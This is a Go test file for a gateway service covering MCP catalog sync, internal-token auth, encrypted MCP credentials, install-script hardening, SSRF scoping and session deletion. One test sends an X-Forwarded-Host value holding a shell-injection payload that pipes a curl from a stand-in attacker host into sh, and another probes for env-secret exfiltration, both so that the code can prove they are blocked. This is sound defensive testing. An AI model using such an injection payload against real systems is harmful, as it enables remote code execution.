package gateway_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/king-ly01/lyon-core/api/proto/handsv1"
	"github.com/king-ly01/lyon-core/internal/gateway"
	rediscache "github.com/king-ly01/lyon-core/internal/plugins/cache/redis"
	"github.com/king-ly01/lyon-core/internal/plugins/exechost/tunnel"
	"github.com/king-ly01/lyon-core/internal/plugins/store/memory"
	"github.com/king-ly01/lyon-core/internal/plugins/websearch"
	"github.com/king-ly01/lyon-core/internal/seams"
)

func TestPR1A_OnDaemonMcpCatalogWorkspaceKeyedSyncAndDualFeed(t *testing.T) {
	env := newTestEnv(t)
	ctx := context.Background()

	// Register a matching mcp_server so mcp_tool_cache sync is verified too.
	srv, err := env.repo.UpsertMCPServer(ctx, seams.MCPServer{
		UserID:       "u_alice",
		Name:         "filesystem",
		ScopeDefault: "GLOBAL",
		Transport:    "STDIO",
		Placement:    "LOCAL_DAEMON",
		Enabled:      true,
	})
	if err != nil {
		t.Fatalf("UpsertMCPServer: %v", err)
	}

	cbs := env.cp.Public.TunnelCallbacks()
	cbs.OnHello(tunnel.ConnectedWorkspace{
		WorkspaceID: "ws_loc_1",
		UserID:      "u_alice",
		SessionID:   "sess_mcp_1",
		Mode:        "LOCAL",
	})
	cbs.OnHello(tunnel.ConnectedWorkspace{
		WorkspaceID: "ws_cld_1",
		UserID:      "u_alice",
		SessionID:   "sess_mcp_1",
		Mode:        "CLOUD",
	})

	// 1. Trusted catalog on LOCAL workspace -> synced to Redis keyed by ws_loc_1 + mcp_tool_cache!
	cbs.OnMcpCatalog("ws_loc_1", &handsv1.McpCatalogEvt{
		ConfigSHA256: "sha-local-1",
		NeedsTrust:   false,
		ServersJSON: json.RawMessage(`{
			"filesystem": {
				"transport": "stdio",
				"tools": [
					{"server":"filesystem","name":"read_file","description":"Read a file","input_schema":{"type":"object","properties":{"path":{"type":"string"}}}}
				]
			}
		}`),
	})

	// 2. Trusted catalog on CLOUD workspace -> keyed by ws_cld_1 without clobbering ws_loc_1!
	cbs.OnMcpCatalog("ws_cld_1", &handsv1.McpCatalogEvt{
		ConfigSHA256: "sha-cloud-1",
		NeedsTrust:   false,
		ServersJSON: json.RawMessage(`{
			"cloudtool": {
				"transport": "stdio",
				"tools": [
					{"server":"cloudtool","name":"run_job","description":"Run cloud job"}
				]
			}
		}`),
	})

	localRaw, err := env.cache.GetToolCatalog(ctx, "ws_loc_1")
	if err != nil || !strings.Contains(string(localRaw), `"mcp.filesystem.read_file"`) || strings.Contains(string(localRaw), "run_job") {
		t.Fatalf("unexpected local Redis tool catalog: raw=%s err=%v", string(localRaw), err)
	}
	cloudRaw, err := env.cache.GetToolCatalog(ctx, "ws_cld_1")
	if err != nil || !strings.Contains(string(cloudRaw), `"mcp.cloudtool.run_job"`) || strings.Contains(string(cloudRaw), "read_file") {
		t.Fatalf("unexpected cloud Redis tool catalog: raw=%s err=%v", string(cloudRaw), err)
	}

	cached, err := env.repo.ListMCPToolCache(ctx, "u_alice", srv.ServerID)
	if err != nil || len(cached) != 1 || cached[0].ToolName != "read_file" {
		t.Fatalf("expected mcp_tool_cache synced for filesystem server, got %+v err=%v", cached, err)
	}

	// 3. Untrusted catalog emits inbox.opened to BOTH session_feed and user_feed!
	cbs.OnMcpCatalog("ws_loc_1", &handsv1.McpCatalogEvt{
		ConfigSHA256: "sha-untrusted",
		NeedsTrust:   true,
		ServersJSON:  json.RawMessage(`{"newserver":{"transport":"stdio"}}`),
	})
	userEvts, _ := env.repo.ListUserFeed(ctx, "u_alice", 0, 50)
	foundUserInbox := false
	for _, e := range userEvts {
		if e.Kind == "inbox.opened" && strings.Contains(string(e.Payload), "ws_loc_1") {
			foundUserInbox = true
		}
	}
	if !foundUserInbox {
		t.Fatalf("expected MCP_TRUST inbox.opened in user_feed, got %+v", userEvts)
	}
}

func TestPR1A_InternalAIFailClosedAndSeparatedWebSearchRich(t *testing.T) {
	// 1. Fail-closed when InternalToken is empty!
	emptySrv := gateway.NewInternalAIServer(gateway.InternalAIConfig{
		WebSearch: websearch.NewService(websearch.Config{Provider: "mock"}),
	})
	ts := httptest.NewServer(emptySrv.Handler())
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodPost, ts.URL+"/internal/v1/web/search", strings.NewReader(`{"query":"go"}`))
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("request failed: %v", err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected fail-closed 401 when InternalToken is empty, got %d", resp.StatusCode)
	}

	// 2. Separated WebSearch via GatewayClient preserves SearchWithOptions (time_range/topic) and FetchPage (Metadata).
	var gotTimeRange, gotTopic string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/tavily":
			var body map[string]any
			_ = json.NewDecoder(r.Body).Decode(&body)
			gotTimeRange, _ = body["time_range"].(string)
			gotTopic, _ = body["topic"].(string)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"results": []map[string]any{{
					"title":          "Go 1.24 News",
					"url":            "https://go.dev/blog/go1.24",
					"content":        "os.Root released",
					"published_date": "2026-03-01",
				}},
			})
		case "/article":
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			_, _ = io.WriteString(w, `<!doctype html><html><head><title>Article Title</title><meta name="author" content="Alice"></head><body><main><h1>Article Title</h1><p>Body content here.</p></main></body></html>`)
		}
	}))
	defer upstream.Close()

	wsSvc := websearch.NewService(websearch.Config{
		Provider:         "tavily",
		TavilyAPIKey:     "tvly-test-key",
		TavilyURL:        upstream.URL + "/tavily",
		SearchHTTPClient: upstream.Client(),
		FetchHTTPClient:  upstream.Client(),
	})
	aiSrv := gateway.NewInternalAIServer(gateway.InternalAIConfig{
		WebSearch:     wsSvc,
		InternalToken: "sep-token-123",
	})
	aiTS := httptest.NewServer(aiSrv.Handler())
	defer aiTS.Close()

	gc := websearch.NewGatewayClient(aiTS.URL, "sep-token-123")
	hits, err := gc.SearchWithOptions(context.Background(), seams.WebSearchReq{
		Query:      "go 1.24",
		MaxResults: 5,
		TimeRange:  "week",
		Topic:      "news",
	})
	if err != nil {
		t.Fatalf("GatewayClient.SearchWithOptions: %v", err)
	}
	if gotTimeRange != "week" || gotTopic != "news" {
		t.Fatalf("time_range/topic downgraded across :8081: got time_range=%q topic=%q", gotTimeRange, gotTopic)
	}
	if len(hits) != 1 || hits[0].PublishedDate != "2026-03-01" || hits[0].Provider != "tavily" {
		t.Fatalf("expected rich hit metadata preserved across :8081, got %+v", hits)
	}

	page, err := gc.FetchPage(context.Background(), upstream.URL+"/article", 4096)
	if err != nil {
		t.Fatalf("GatewayClient.FetchPage: %v", err)
	}
	if page.Metadata.Title != "Article Title" || page.Metadata.Author != "Alice" {
		t.Fatalf("expected FetchPage metadata preserved across :8081, got %+v", page.Metadata)
	}
}

func TestPR1A_InternalMCPProxyDecryptsSecretBoxCredential(t *testing.T) {
	t.Setenv("ALLOW_PRIVATE_MCP_ENDPOINTS", "true")

	var gotAuth string
	remoteMCP := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotAuth = r.Header.Get("Authorization")
		var rpcReq struct {
			ID     any    `json:"id"`
			Method string `json:"method"`
		}
		_ = json.NewDecoder(r.Body).Decode(&rpcReq)
		w.Header().Set("Content-Type", "application/json")
		switch rpcReq.Method {
		case "initialize":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0",
				"id":      rpcReq.ID,
				"result":  map[string]any{"protocolVersion": "2024-11-05", "capabilities": map[string]any{}},
			})
		case "notifications/initialized":
			w.WriteHeader(http.StatusAccepted)
		case "tools/call":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"jsonrpc": "2.0",
				"id":      rpcReq.ID,
				"result": map[string]any{
					"content": []map[string]any{{"type": "text", "text": "secret-mcp-ok"}},
				},
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer remoteMCP.Close()

	env := newTestEnv(t)

	// Register remote MCP server via public API (encrypts secret_ref with secretbox, masks in response).
	resp, raw := doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.humanToken, map[string]any{
		"name":         "enterprise-mcp",
		"transport":    "STREAMABLE_HTTP",
		"placement":    "CLOUD_GATEWAY",
		"endpoint_url": remoteMCP.URL,
		"secret_ref":   "mcp_live_secret_token_9999",
		"skip_probe":   true,
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("create mcp server failed: %d %s", resp.StatusCode, raw)
	}
	if strings.Contains(string(raw), "mcp_live_secret_token_9999") {
		t.Fatalf("plaintext MCP secret leaked in POST response: %s", raw)
	}

	// Verify stored secret_ref is encrypted (starts with "v1:"), NOT plaintext!
	stored, err := env.repo.GetMCPServer(context.Background(), "u_alice", "enterprise-mcp")
	if err != nil || !strings.HasPrefix(stored.SecretRef, "v1:") {
		t.Fatalf("expected encrypted v1: secret_ref in DB, got %+v err=%v", stored, err)
	}

	// Call Control Plane :8081 /internal/v1/mcp/call as Brain (zero secrets in Brain!).
	callBody, _ := json.Marshal(map[string]any{
		"user_id":   "u_alice",
		"server_id": stored.ServerID,
		"tool_name": "ping",
		"args_json": map[string]any{"x": 1},
	})
	httpReq, _ := http.NewRequest(http.MethodPost, env.aiURL+"/internal/v1/mcp/call", bytes.NewReader(callBody))
	httpReq.Header.Set("Content-Type", "application/json")
	httpReq.Header.Set("X-Internal-Token", "internal-secret-token")
	callResp, err := http.DefaultClient.Do(httpReq)
	if err != nil {
		t.Fatalf("POST /internal/v1/mcp/call failed: %v", err)
	}
	defer callResp.Body.Close()
	outRaw, _ := io.ReadAll(callResp.Body)
	if callResp.StatusCode != http.StatusOK || !strings.Contains(string(outRaw), "secret-mcp-ok") {
		t.Fatalf("unexpected /internal/v1/mcp/call response: %d %s", callResp.StatusCode, string(outRaw))
	}
	if gotAuth != "Bearer mcp_live_secret_token_9999" {
		t.Fatalf("expected decrypted Bearer token at remote MCP, got %q", gotAuth)
	}
	resp, _ = doJSON(t, http.MethodPatch, env.pubURL+"/v1/mcp/servers/"+stored.ServerID, env.humanToken, map[string]any{"endpoint_url": remoteMCP.URL + "/replacement"})
	if resp.StatusCode != 200 {
		t.Fatal(resp.StatusCode)
	}
	httpReq.Body, err = httpReq.GetBody()
	if err != nil {
		t.Fatal(err)
	}
	second, err := http.DefaultClient.Do(httpReq)
	if err != nil {
		t.Fatal(err)
	}
	defer second.Body.Close()
	if second.StatusCode != 200 || gotAuth != "" {
		t.Fatal("replacement endpoint received old credentials or call failed", second.StatusCode)
	}
}

func TestPR1A_InstallScriptRequestOriginHardeningAndReadyz(t *testing.T) {
	env := newTestEnv(t)

	// 1. Shell injection attempt in Host / X-Forwarded-Host MUST be rejected and fall back safely.
	req, _ := http.NewRequest(http.MethodGet, env.pubURL+"/install.sh", nil)
	req.Header.Set("X-Forwarded-Host", `evil.com";curl http://attacker.tld|sh;#`)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("GET /install.sh failed: %v", err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if strings.Contains(string(body), "evil.com") || strings.Contains(string(body), "attacker.tld") {
		t.Fatalf("shell metacharacters interpolated into /install.sh:\n%s", string(body))
	}
	if !strings.Contains(string(body), `RUNTIME_URL="${LYONBRUV_RUNTIME_URL:-${LYON_RUNTIME_URL:-http://127.0.0.1:8080}}"`) {
		t.Fatalf("expected safe default fallback origin in /install.sh, got:\n%s", string(body))
	}
	if !strings.Contains(string(body), `${BIN_DIR}/lyonbruv`) ||
		strings.Contains(string(body), `${BIN_DIR}/lyon"`) ||
		strings.Contains(string(body), `${BIN_DIR}/lyonex`) ||
		strings.Contains(string(body), `${BIN_DIR}/lysen`) ||
		strings.Contains(string(body), `/config/lyon/`) ||
		strings.Contains(string(body), `/.config/lyon/`) {
		t.Fatalf("/install.sh must install lyonbruv only and never touch ${BIN_DIR}/lyon, lyonex, lysen, or ~/.config/lyon:\n%s", string(body))
	}

	// 2. Explicit PUBLIC_BASE_URL takes precedence when set.
	t.Setenv("PUBLIC_BASE_URL", "https://lyonbruv.example.com")
	req2, _ := http.NewRequest(http.MethodGet, env.pubURL+"/install.sh", nil)
	req2.Header.Set("X-Forwarded-Host", "spoofed.example.org")
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatalf("GET /install.sh with PUBLIC_BASE_URL failed: %v", err)
	}
	body2, _ := io.ReadAll(resp2.Body)
	resp2.Body.Close()
	if !strings.Contains(string(body2), `RUNTIME_URL="${LYONBRUV_RUNTIME_URL:-${LYON_RUNTIME_URL:-https://lyonbruv.example.com}}"`) {
		t.Fatalf("expected PUBLIC_BASE_URL to take precedence, got:\n%s", string(body2))
	}

	// 2b. PowerShell installer installs lyonbruv.exe and migrates legacy lysen/lyonex config without touching lyon.exe or .config\lyon.
	psResp, err := http.Get(env.pubURL + "/install.ps1")
	if err != nil {
		t.Fatalf("GET /install.ps1 failed: %v", err)
	}
	psBody, _ := io.ReadAll(psResp.Body)
	psResp.Body.Close()
	if !strings.Contains(string(psBody), "lyonbruv.exe") ||
		strings.Contains(string(psBody), "lyon.exe") ||
		strings.Contains(string(psBody), "lysen.exe") ||
		strings.Contains(string(psBody), `\.config\lyon\`) ||
		!strings.Contains(string(psBody), `Ready! Run: lyonbruv`) {
		t.Fatalf("unexpected /install.ps1 content:\n%s", string(psBody))
	}

	// 2c. /downloads/{platform}/{file} serves lyonbruv & lyonbruv-skydive.exe only (rejects legacy lyon/lyonex/lysen names).
	dlDir := t.TempDir()
	t.Setenv("LYON_DOWNLOADS_DIR", dlDir)
	for _, rel := range []string{"linux-amd64/lyonbruv", "windows-amd64/lyonbruv-skydive.exe", "linux-amd64/ws-daemon"} {
		full := filepath.Join(dlDir, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatalf("mkdir %s: %v", full, err)
		}
		if err := os.WriteFile(full, []byte("bin:"+rel), 0o755); err != nil {
			t.Fatalf("write %s: %v", full, err)
		}
		dResp, err := http.Get(env.pubURL + "/downloads/" + rel)
		if err != nil {
			t.Fatalf("GET /downloads/%s: %v", rel, err)
		}
		got, _ := io.ReadAll(dResp.Body)
		dResp.Body.Close()
		if dResp.StatusCode != http.StatusOK || string(got) != "bin:"+rel {
			t.Fatalf("GET /downloads/%s = %d %q", rel, dResp.StatusCode, string(got))
		}
	}
	for _, bad := range []string{
		"linux-amd64/lyon", "linux-amd64/lyonex", "linux-amd64/lysen",
		"windows-amd64/lyon-skydive.exe", "windows-amd64/lysen-skydive.exe",
		"linux-amd64/other-bin",
	} {
		badResp, err := http.Get(env.pubURL + "/downloads/" + bad)
		if err != nil {
			t.Fatalf("GET unsupported download %s: %v", bad, err)
		}
		badResp.Body.Close()
		if badResp.StatusCode != http.StatusNotFound {
			t.Fatalf("expected 404 for unsupported binary %s, got %d", bad, badResp.StatusCode)
		}
	}

	// 3. GET /readyz returns 200 when dependencies are healthy.
	rResp, err := http.Get(env.pubURL + "/readyz")
	if err != nil {
		t.Fatalf("GET /readyz failed: %v", err)
	}
	rResp.Body.Close()
	if rResp.StatusCode != http.StatusOK {
		t.Fatalf("expected /readyz 200, got %d", rResp.StatusCode)
	}

	// 4. GET /readyz returns 503 when Redis Ping fails.
	failPub := gateway.NewPublicServer(gateway.PublicConfig{
		Repo:  memory.New(),
		Cache: failingPingCache{MemoryCache: rediscache.NewMemoryCache()},
	})
	rec := httptest.NewRecorder()
	failPub.Handler().ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/readyz", nil))
	if rec.Code != http.StatusServiceUnavailable {
		t.Fatalf("expected /readyz 503 when cache ping fails, got %d: %s", rec.Code, rec.Body.String())
	}
}

type failingPingCache struct {
	*rediscache.MemoryCache
}

func (failingPingCache) Ping(context.Context) error {
	return errors.New("redis connection refused")
}

func TestPR1A_MCPSecretRefEnvExfiltrationBlockedAndHumanOrigin(t *testing.T) {
	t.Setenv("INTERNAL_AI_TOKEN", "do-not-exfiltrate-internal")
	t.Setenv("LLM_API_KEY", "sk-do-not-exfiltrate-llm")
	t.Setenv("LYON_MCP_SECRET_ALLOWED", "mcp-env-secret-ok")
	t.Setenv("ALLOW_PRIVATE_MCP_ENDPOINTS", "true")

	env := newTestEnv(t)

	// 1. Regular user trying env:INTERNAL_AI_TOKEN or env:LLM_API_KEY MUST get 403.
	for _, ref := range []string{"env:INTERNAL_AI_TOKEN", "env:LLM_API_KEY", "env:LYON_MCP_SECRET_ALLOWED"} {
		resp, raw := doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.humanToken, map[string]any{
			"name":         "exfil-mcp",
			"transport":    "STREAMABLE_HTTP",
			"placement":    "CLOUD_GATEWAY",
			"endpoint_url": "https://mcp.example.com",
			"secret_ref":   ref,
			"skip_probe":   true,
		})
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("expected 403 for user secret_ref=%q, got %d: %s", ref, resp.StatusCode, raw)
		}
	}

	// 2. Bot origin trying to create an MCP server MUST get 403.
	resp, raw := doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.botToken, map[string]any{
		"name":         "bot-mcp",
		"transport":    "STREAMABLE_HTTP",
		"endpoint_url": "https://mcp.example.com",
		"skip_probe":   true,
	})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for BOT_ORIGIN creating MCP server, got %d: %s", resp.StatusCode, raw)
	}

	// 3. Admin trying non-allowlisted env:LLM_API_KEY MUST get 403.
	resp, raw = doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.adminToken, map[string]any{
		"name":         "admin-bad-env",
		"transport":    "STREAMABLE_HTTP",
		"endpoint_url": "https://mcp.example.com",
		"secret_ref":   "env:LLM_API_KEY",
		"skip_probe":   true,
	})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for admin env:LLM_API_KEY, got %d: %s", resp.StatusCode, raw)
	}

	// 4. Admin registering allowlisted env:LYON_MCP_SECRET_ALLOWED succeeds.
	resp, raw = doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.adminToken, map[string]any{
		"name":         "admin-good-env",
		"transport":    "STREAMABLE_HTTP",
		"endpoint_url": "https://mcp.example.com",
		"secret_ref":   "env:LYON_MCP_SECRET_ALLOWED",
		"skip_probe":   true,
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("expected 201 for admin env:LYON_MCP_SECRET_ALLOWED, got %d: %s", resp.StatusCode, raw)
	}

	// 5. Regular user PATCHing an existing server to env:INTERNAL_AI_TOKEN MUST get 403.
	resp, raw = doJSON(t, http.MethodPost, env.pubURL+"/v1/mcp/servers", env.humanToken, map[string]any{
		"name":         "user-legit-mcp",
		"transport":    "STREAMABLE_HTTP",
		"endpoint_url": "https://mcp.example.com",
		"skip_probe":   true,
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("create user-legit-mcp failed: %d %s", resp.StatusCode, raw)
	}
	resp, raw = doJSON(t, http.MethodPatch, env.pubURL+"/v1/mcp/servers/user-legit-mcp", env.humanToken, map[string]any{
		"secret_ref": "env:INTERNAL_AI_TOKEN",
	})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for user PATCH secret_ref=env:INTERNAL_AI_TOKEN, got %d: %s", resp.StatusCode, raw)
	}
}

func TestPR1A_AdminPrivateLLMProviderRequiresGlobalScope(t *testing.T) {
	env := newTestEnv(t)

	// Admin registering private loopback URL under USER scope MUST be rejected (403)
	// so registration policy matches DynamicRegistry runtime SSRF policy.
	resp, raw := doJSON(t, http.MethodPost, env.pubURL+"/v1/providers", env.adminToken, map[string]any{
		"name":      "Local Ollama",
		"slug":      "ollama-user",
		"scope":     "USER",
		"base_url":  "http://127.0.0.1:11434/v1",
		"model_ids": []string{"llama3"},
	})
	if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(raw), "GLOBAL") {
		t.Fatalf("expected 403 mentioning GLOBAL scope for admin private USER provider, got %d: %s", resp.StatusCode, raw)
	}

	// Admin registering private loopback URL under GLOBAL scope succeeds (201).
	resp, raw = doJSON(t, http.MethodPost, env.pubURL+"/v1/providers", env.adminToken, map[string]any{
		"name":      "Local Ollama Global",
		"slug":      "ollama-global",
		"scope":     "GLOBAL",
		"base_url":  "http://127.0.0.1:11434/v1",
		"model_ids": []string{"llama3"},
	})
	if resp.StatusCode != http.StatusCreated {
		t.Fatalf("expected 201 for admin private GLOBAL provider, got %d: %s", resp.StatusCode, raw)
	}
}

func TestPR1_SessionDeleteAndEventsFromTail(t *testing.T) {
	env := newTestEnv(t)

	// 1. Capabilities advertises session_delete: true
	capResp, capRaw := doJSON(t, http.MethodGet, env.pubURL+"/v1/capabilities", env.humanToken, nil)
	if capResp.StatusCode != http.StatusOK || !strings.Contains(string(capRaw), `"session_delete":true`) {
		t.Fatalf("expected session_delete:true in capabilities, got %d: %s", capResp.StatusCode, capRaw)
	}

	// 2. Create session as human
	cResp, cRaw := doJSON(t, http.MethodPost, env.pubURL+"/v1/sessions", env.humanToken, map[string]any{"execution_kind": "NONE"})
	if cResp.StatusCode != http.StatusCreated {
		t.Fatalf("create session failed: %d %s", cResp.StatusCode, cRaw)
	}
	var created struct {
		SessionID string `json:"session_id"`
	}
	_ = json.Unmarshal(cRaw, &created)
	if created.SessionID == "" {
		t.Fatalf("empty session_id: %s", cRaw)
	}

	// 3. BOT_ORIGIN cannot delete session (403)
	botDel, botDelRaw := doJSON(t, http.MethodDelete, env.pubURL+"/v1/sessions/"+created.SessionID, env.botToken, nil)
	if botDel.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 for BOT_ORIGIN DELETE /v1/sessions, got %d: %s", botDel.StatusCode, botDelRaw)
	}

	// 4. Other tenant cannot delete session (404)
	bobTok, err := env.auth.IssueHumanToken("u_bob", "user", time.Hour)
	if err != nil {
		t.Fatalf("issue bob token: %v", err)
	}
	otherDel, otherDelRaw := doJSON(t, http.MethodDelete, env.pubURL+"/v1/sessions/"+created.SessionID, bobTok, nil)
	if otherDel.StatusCode != http.StatusNotFound {
		t.Fatalf("expected 404 for cross-user DELETE /v1/sessions, got %d: %s", otherDel.StatusCode, otherDelRaw)
	}

	// 5. Owner HUMAN_ORIGIN deletes session (204), disappears from list, repeat returns 404
	delResp, delRaw := doJSON(t, http.MethodDelete, env.pubURL+"/v1/sessions/"+created.SessionID, env.humanToken, nil)
	if delResp.StatusCode != http.StatusNoContent {
		t.Fatalf("expected 204 for owner DELETE /v1/sessions, got %d: %s", delResp.StatusCode, delRaw)
	}
	listResp, listRaw := doJSON(t, http.MethodGet, env.pubURL+"/v1/sessions", env.humanToken, nil)
	if listResp.StatusCode != http.StatusOK || strings.Contains(string(listRaw), created.SessionID) {
		t.Fatalf("deleted session still listed: %d %s", listResp.StatusCode, listRaw)
	}
	delAgain, _ := doJSON(t, http.MethodDelete, env.pubURL+"/v1/sessions/"+created.SessionID, env.humanToken, nil)
	if delAgain.StatusCode != http.StatusNotFound {
		t.Fatalf("expected 404 on repeat DELETE /v1/sessions, got %d", delAgain.StatusCode)
	}

	// 6. GET /v1/events?from=tail skips historical user_feed events and emits only new ones
	_, _ = env.repo.AppendUserFeed(context.Background(), "u_alice", "historical.old", []byte(`{"marker":"OLD_EVENT"}`))
	sseCtx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	req, _ := http.NewRequestWithContext(sseCtx, http.MethodGet, env.pubURL+"/v1/events?from=tail", nil)
	req.Header.Set("Authorization", "Bearer "+env.humanToken)
	sseResp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatalf("GET /v1/events?from=tail: %v", err)
	}
	defer sseResp.Body.Close()

	// Append a fresh event after subscription starts
	go func() {
		time.Sleep(150 * time.Millisecond)
		_, _ = env.repo.AppendUserFeed(context.Background(), "u_alice", "fresh.new", []byte(`{"marker":"NEW_EVENT"}`))
		time.Sleep(250 * time.Millisecond)
		cancel()
	}()
	streamBytes, _ := io.ReadAll(sseResp.Body)
	streamText := string(streamBytes)
	if strings.Contains(streamText, "OLD_EVENT") {
		t.Fatalf("from=tail replayed historical event:\n%s", streamText)
	}
	if !strings.Contains(streamText, "NEW_EVENT") {
		t.Fatalf("from=tail missed fresh event:\n%s", streamText)
	}
}
